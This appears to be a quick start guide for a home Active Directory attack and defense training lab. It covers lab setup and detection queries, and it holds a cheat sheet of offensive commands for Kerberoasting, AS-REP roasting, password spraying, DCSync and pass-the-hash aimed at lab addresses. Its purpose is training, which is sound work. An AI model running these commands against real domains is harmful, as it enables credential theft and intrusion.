# Quick Start Guide - Active Directory Attack and Defense Lab

## Getting Started

This guide helps you quickly set up and start using the Active Directory Attack and Defense lab for security training and research.

## Prerequisites

Before starting, ensure you have:
- [ ] Basic understanding of Active Directory concepts
- [ ] Familiarity with Windows PowerShell
- [ ] Basic Linux command line knowledge
- [ ] Virtualization software (VMware, VirtualBox, etc.)
- [ ] At least 32GB RAM and 500GB storage available

## Quick Setup (30 minutes)

### 1. Download Required Software
```bash
# Download Windows Server 2022 Evaluation
# https://www.microsoft.com/en-us/evalcenter/evaluate-windows-server-2022

# Download Windows 11 Evaluation
# https://www.microsoft.com/en-us/evalcenter/evaluate-windows-11-enterprise

# Download Kali Linux
# https://www.kali.org/get-kali/#kali-virtual-machines

# Download Ubuntu 20.04 LTS
# https://ubuntu.com/download/server
```

### 2. Basic Lab Setup
1. **Create Virtual Networks**
   - Management: 192.168.1.0/24
   - Corporate: 192.168.10.0/24
   - Attack: 192.168.200.0/24

2. **Deploy Virtual Machines**
   - Domain Controller (Windows Server 2022)
   - 2 Client Workstations (Windows 11/10)
   - SIEM Server (Ubuntu 20.04)
   - Attack Machine (Kali Linux)

3. **Configure Domain Controller**
```powershell
# Install AD DS Role
Install-WindowsFeature -Name AD-Domain-Services -IncludeManagementTools

# Promote to Domain Controller
Install-ADDSForest -DomainName "adlab.local" -SafeModeAdministratorPassword (ConvertTo-SecureString "P@ssw0rd123!" -AsPlainText -Force) -Force

# Restart server
Restart-Computer
```

## Essential Commands Cheat Sheet

### Reconnaissance Commands
```bash
# Kali Linux - Network Discovery
nmap -sC -sV 192.168.1.0/24

# User enumeration
enum4linux -a 192.168.1.10

# LDAP enumeration
ldapsearch -x -h 192.168.1.10 -b "DC=adlab,DC=local"

# DNS enumeration
dig @192.168.1.10 adlab.local ANY
```

### Attack Commands
```bash
# Kerberoasting
GetUserSPNs.py adlab.local/user:password -dc-ip 192.168.1.10 -request

# AS-REP Roasting
GetNPUsers.py adlab.local/user:password -dc-ip 192.168.1.10 -request

# Password Spraying
crackmapexec smb 192.168.1.10 -u users.txt -p 'Password123!' --continue-on-success

# DCSync (requires high privileges)
secretsdump.py adlab.local/administrator:password@192.168.1.10

# Pass-the-Hash
crackmapexec smb 192.168.1.10 -u administrator -H hash_value
```

### Detection Commands
```powershell
# Windows - Check for failed logins
Get-WinEvent -FilterHashtable @{LogName='Security'; ID=4625} | Select-Object -First 10

# Monitor Kerberos activity
Get-WinEvent -FilterHashtable @{LogName='Security'; ID=4769} | Where-Object {$_.Message -match "0x17"}

# Check for DCSync activity
Get-WinEvent -FilterHashtable @{LogName='Security'; ID=4662} | Where-Object {$_.Message -match "1131f6aa-9c07-11d1-f79f-00c04fc2dcd2"}

# PowerShell execution monitoring
Get-WinEvent -FilterHashtable @{LogName='Microsoft-Windows-PowerShell/Operational'; ID=4104}
```

## Quick Attack Scenarios

### Scenario 1: Basic Kerberoasting (15 minutes)
1. **Setup**: Ensure you have valid domain credentials
2. **Execute**: Run automated attack script
   ```bash
   cd /Users/kali/Codes/ad_lab/scripts/attack_scripts/
   python3 ad_attack_framework.py -d adlab.local -dc 192.168.1.10 -u user -p password --attacks kerberoast
   ```
3. **Detect**: Monitor Windows Security Event 4769
4. **Analyze**: Review generated hashes and detection logs

### Scenario 2: Password Spraying (20 minutes)
1. **Prepare**: Create user list from domain enumeration
2. **Execute**: Test common passwords against multiple accounts
3. **Monitor**: Watch for Event ID 4625 patterns
4. **Response**: Implement account lockout policies

### Scenario 3: Lateral Movement (25 minutes)
1. **Initial Access**: Use compromised credentials
2. **Enumerate**: Find accessible systems
3. **Move**: Use various lateral movement techniques
4. **Track**: Monitor authentication logs across systems

## Detection Laboratory Exercises

### Exercise 1: SIEM Setup (30 minutes)
```bash
# Install Splunk Universal Forwarder on Windows machines
# Configure log forwarding to SIEM server
# Create basic dashboards for AD monitoring
```

### Exercise 2: Custom Detection Rules (45 minutes)
```bash
# Create Splunk searches for common attacks
# Implement alerting for suspicious activities
# Test detection rules with simulated attacks
```

### Exercise 3: Incident Response (60 minutes)
```bash
# Simulate a full attack chain
# Practice incident detection and containment
# Generate forensic reports and timelines
```

## Common Troubleshooting

### Network Connectivity Issues
```powershell
# Test basic connectivity
Test-NetConnection -ComputerName DC01.adlab.local -Port 389

# Check DNS resolution
nslookup adlab.local

# Verify firewall rules
Get-NetFirewallRule | Where-Object {$_.Enabled -eq "True"}
```

### Authentication Problems
```powershell
# Check domain trust
nltest /sc_query:adlab.local

# Reset computer account
Reset-ComputerMachinePassword

# Verify time synchronization
w32tm /query /status
```

### Tool Issues
```bash
# Update Kali tools
sudo apt update && sudo apt upgrade

# Install missing Python packages
pip3 install impacket

# Check tool permissions
chmod +x tool_name
```

## Lab Maintenance

### Weekly Tasks
- [ ] Update all VMs with latest patches
- [ ] Rotate passwords and certificates
- [ ] Clear old log files to free space
- [ ] Backup VM snapshots
- [ ] Review and update detection rules

### Monthly Tasks
- [ ] Full VM backup
- [ ] Security tool updates
- [ ] Lab configuration review
- [ ] Documentation updates
- [ ] Performance optimization

## Safety Guidelines

### Important Reminders
⚠️ **WARNING**: This lab contains intentionally vulnerable configurations
- **NEVER** connect lab environment to production networks
- **ALWAYS** use isolated virtual networks
- **REGULARLY** take VM snapshots before testing
- **IMMEDIATELY** restore from snapshots if systems are compromised
- **DOCUMENT** all changes and findings

### Ethical Guidelines
- Use this lab only for authorized educational purposes
- Respect intellectual property and licensing terms
- Do not use learned techniques against unauthorized targets
- Report any discovered vulnerabilities responsibly
- Maintain confidentiality of lab configurations

## Getting Help

### Resources
- **Documentation**: `/docs/` directory contains detailed guides
- **Scripts**: `/scripts/` directory has automation tools
- **Configs**: `/configs/` directory contains configuration files
- **Community**: Join AD security communities and forums
- **Training**: Consider formal cybersecurity courses

### Contact Information
- **Lab Issues**: Create GitHub issues for bugs/improvements
- **Security Questions**: Consult SANS, NIST, and vendor documentation
- **Tool Support**: Check official tool documentation and communities

## Next Steps

After completing the quick start:
1. **Read Full Documentation**: Review all guides in `/docs/`
2. **Practice Scenarios**: Work through all attack/defense scenarios
3. **Customize Lab**: Adapt to your specific learning goals
4. **Join Community**: Participate in cybersecurity forums
5. **Advance Skills**: Consider certification programs

---

**Happy Learning!** 🛡️🔍

Remember: The goal is to improve defensive capabilities, not to cause harm. Use this knowledge responsibly to protect organizations and users.
